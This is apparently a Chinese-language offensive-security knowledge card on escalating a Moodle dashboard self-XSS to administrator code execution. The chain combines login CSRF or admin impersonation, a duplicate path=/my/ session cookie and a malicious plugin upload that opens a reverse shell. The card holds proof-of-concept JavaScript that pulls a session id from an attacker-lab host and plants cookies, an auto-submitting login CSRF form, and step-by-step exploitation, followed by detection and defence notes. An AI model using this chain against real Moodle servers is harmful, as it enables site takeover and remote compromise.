---
id: web-generic-xss-self-xss-dashboard-login-csrf-path-cookie-admin-rce
title: Moodle self-XSS 放大为管理员 RCE：仪表板任意 HTML 块 + 登录 CSRF（或管理员 Log in as 模拟）把受害者引入攻击者仪表板，再借 path=/my/ 双会话 Cookie 以管理员会话上传恶意插件
type: scenario
domain: web
path: web/generic/xss
technique: moodle-self-xss-login-csrf-path-cookie-admin-rce
tags:
- web
- xss
- self-xss
- csrf
- login-csrf
- moodle
- path-cookie
- session
- plugin-upload
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T21:56:57+08:00'
  notes: 已对照原文全文核对：Moodle 仪表板 HTML 块 self-XSS、登录表单无 CSRF 保护的登录 CSRF（POST /login/index.php username=attacker&password=Password1!）、moodle.js 两阶段脚本、plugin.zip 插件上传与 version.php 反向 shell、管理员 Log in as 模拟替代路径均与原文一致；原文无 CVE/受影响版本（仅实验环境 moodle.lab.local），未设 affected_versions。
url: /docs/web/generic/xss/web-generic-xss-self-xss-dashboard-login-csrf-path-cookie-admin-rce/
draft: false
kb_aliases:
- Moodle self-XSS
- Moodle 仪表板 XSS
- 登录 CSRF 放大 self-XSS
- Moodle 模拟登录 XSS
- Moodle 插件上传 getshell
- self-XSS 升级管理员 RCE
---

## 一句话结论

Moodle 允许用户在自己的个人仪表板 HTML 块中嵌入任意 HTML/JS（self-XSS，本来只有自己可见）；结合登录接口无 CSRF 保护的登录 CSRF（强制受害者浏览器登录进攻击者账号并加载攻击者仪表板里的脚本），脚本再种下 `path=/my/` 的同名会话 Cookie 保留攻击者会话、同时受害者自己的 `path=/` 主会话不变，使后续操作以受害者（admin）会话执行 → 上传恶意插件 → 服务器上代码执行（reverse shell）。即使登录 CSRF 被修，也可诱管理员用 Moodle 的「Log in as / 模拟」功能查看攻击者仪表板达成同样效果。

## 原理

- **self-XSS 的起点**：Moodle 仪表板可添加含脚本的 HTML 块（官方安全声明认为“仅对该用户可见，通常不是安全问题”）。单独看只是 self-XSS。
- **登录 CSRF**：`/login/index.php` 登录表单没有 CSRF token：攻击者页面用隐藏表单 + 自动 `submit()` POST `username=attacker&password=...`，受害者浏览器就被登进攻击者账号，渲染攻击者仪表板。
- **攻击者仪表板里的脚本（第一阶段）**：检测 cookie 里有没有 `poisoned`；没有则 XHR 请求攻击者服务器 `cookie.php` 拿到攻击者的另一个会话 id，用 `document.cookie` 写 `MoodleSession=<attackerCookie>; path=/my/` 和 `poisoned=1; path=/my/`，再 `document.location.replace(logout 链接)` 登出当前攻击者主会话（logout 请求路径不在 /my/ 下，不带 /my/ Cookie，所以新种的 Cookie 不被清掉）。
- **受害者回归自己的账号**：受害者在同一浏览器重新登录自己的账号（原文是 admin）。此后除 `/my/` 之外的所有页面（包括管理面板）都归 admin 会话（`path=/` Cookie）；但打开 `/my/` 时，浏览器同时发送 `path=/my/`（攻击者会话，排前）与 `path=/`（admin）两个同名 Cookie，PHP `$_COOKIE` 取第一个 → 服务端以攻击者会话渲染攻击者仪表板（含脚本）。由于浏览器中有 `poisoned` Cookie，脚本执行第二阶段。
- **第二阶段（提权动作）**：脚本运行在 Moodle 源内，发往其它路径（管理面板/插件上传接口）的请求只携带 `path=/` 的 admin 会话 → 以管理员身份从攻击者服务器下载 `plugin.zip` 并复现 Web 上传插件的请求，安装恶意插件；插件 `version.php` 等在服务器执行 → 反弹 shell。所以“弹框会在攻击者仪表板上”并不妨碍以 admin 权限打接口。
- **登录 CSRF 修复后的替代路径**：Moodle 的「Log in as / 模拟」功能——攻击者设法让管理员模拟（impersonate）攻击者账户、查看攻击者仪表板，脚本照样执行，后续两步相同。

## 触发条件

- 目标为 Moodle（原文实验环境 `http://moodle.lab.local`，含管理员 admin 与低权账户 attacker）；
- 站点允许用户在自己仪表板添加含 HTML/script 的 HTML 块（特性本身）；
- 登录表单无 CSRF 保护（修复前）；若已修，存在可被诱导使用的「Log in as / 模拟」路径；
- 会话 Cookie 非 HttpOnly（可被 JS 写同名 Cookie），且服务端取第一个同名 Cookie、浏览器先发路径更具体的同名 Cookie（见关联卡）；
- 受害者（管理员）会点击攻击者发的链接/打开攻击者页面。

## 利用步骤

1. 攻击者在自己的 Moodle 仪表板 HTML 块放入脚本（moodle.js）。
2. 诱导管理员打开含登录 CSRF 表单向 `http://<moodle>/login/index.php` POST `username=attacker&password=Password1!` 的页面 → 管理员被登录为 attacker → 加载攻击者仪表板 → 脚本第一阶段：写 `path=/my/` 的 attack 会话 Cookie 与 `poisoned`，登出 attacker。
3. 管理员之后用自己的 admin 账号登录；访问 `/my/` 时 PHP 取排前的 `/my/` Cookie → 渲染攻击者仪表板 → `poisoned` 存在 → 第二阶段脚本：从攻击者服务器下载 plugin.zip，以 admin 会话 POST 上传并安装插件。
4. 插件（`version.php` 等）在 Moodle 服务器执行 → 反向 shell。
5. 若登录 CSRF 已修补：诱导管理员用「Log in as / 模拟」进入攻击者账户查看攻击者仪表板，触发同样的第一、二阶段。

## PoC

```javascript
// 攻击者仪表板 HTML 块中的脚本（节选）
let moodleRoot = "http://moodle.lab.local";
let attackerRoot = "http://attacker.lab.local";
if (!document.cookie.includes("poisoned")) {           // 第一阶段
  let req = new XMLHttpRequest();
  req.addEventListener("load", function() {
    let attackerCookie = this.responseText;            // cookie.php 返回的攻击者另一会话 id
    document.cookie = "MoodleSession=" + attackerCookie + "; path=/my/; expires=Thu, 31 Dec 2020 01:00:00 UTC;";
    document.cookie = "poisoned=1; path=/my/; expires=Thu, 31 Dec 2020 01:00:00 UTC;";
    let logoutURL = document.querySelector("a[data-title='logout,moodle']").href;
    document.location.replace(logoutURL);              // 登出 attacker，/my/ Cookie 保留
  });
  req.open("GET", attackerRoot + "/cookie.php");
  req.send();
} else {                                                // 第二阶段：以 admin 会话下载/上传插件
  // 从 attackerRoot 下载 plugin.zip，复现 Web 上传插件的请求（携带 path=/ 的 admin 会话）
  // 安装插件后 version.php 等执行 -> 反向 shell
}
```

```html
<!-- 登录 CSRF：把受害者强制登录到 attacker 账户 -->
<html><body>
<form action="http://moodle.lab.local/login/index.php" method="POST" id="loginform">
  <input type="hidden" name="anchor" value="" />
  <input type="hidden" name="username" value="attacker" />
  <input type="hidden" name="password" value="Password1!" />
</form>
<script>document.getElementById("loginform").submit();</script>
</body></html>
```

## 变体与关联

- 核心组件：[[web-generic-auth-cookie-path-scoped-same-name-session-confusion]]（path=/my/ 同名 Cookie 排序 + PHP 取第一个）。
- 同类 self-XSS 放大卡（不同触发/放大机制）：[[web-generic-xss-self-xss-csrf-auto-create]]（CSRF 让受害者自建资源）、[[web-generic-xss-self-xss-oauth-login-csrf-iframe-sso-escalation]]（OAuth 缺 state 登录 CSRF + iframe SSO）。
- 变体：登录 CSRF 修复后改用管理员「Log in as / 模拟」；最终动作可换成任意管理员操作（新增管理员、改配置、装插件 RCE）。
- 原文视频/仓库展示了「管理员上传恶意插件」与「利用模拟功能攻击管理员」两个演示；仓库给出 moodle.js、cookie.php、plugin 壳等完整文件。

## 检测与防御

- 检测：Cookie 头出现重复 `MoodleSession`（双会话）；`/my/` 请求的会话用户与其它请求不一致；登录后紧跟 logout 且带 `poisoned`/`/my/` Cookie；管理员会话出现非预期的插件上传/异常 XHR 顺序。
- 防御：登录表单加 CSRF token（或 SameSite + 校验）；对仪表板 HTML 块做清洗（禁 `<script>`/事件属性）或只允许纯文本；会话 Cookie 设 `HttpOnly`；服务端拒绝重复同名 Cookie；限制/审计「Log in as / 模拟」功能；监控插件上传与版本变化。
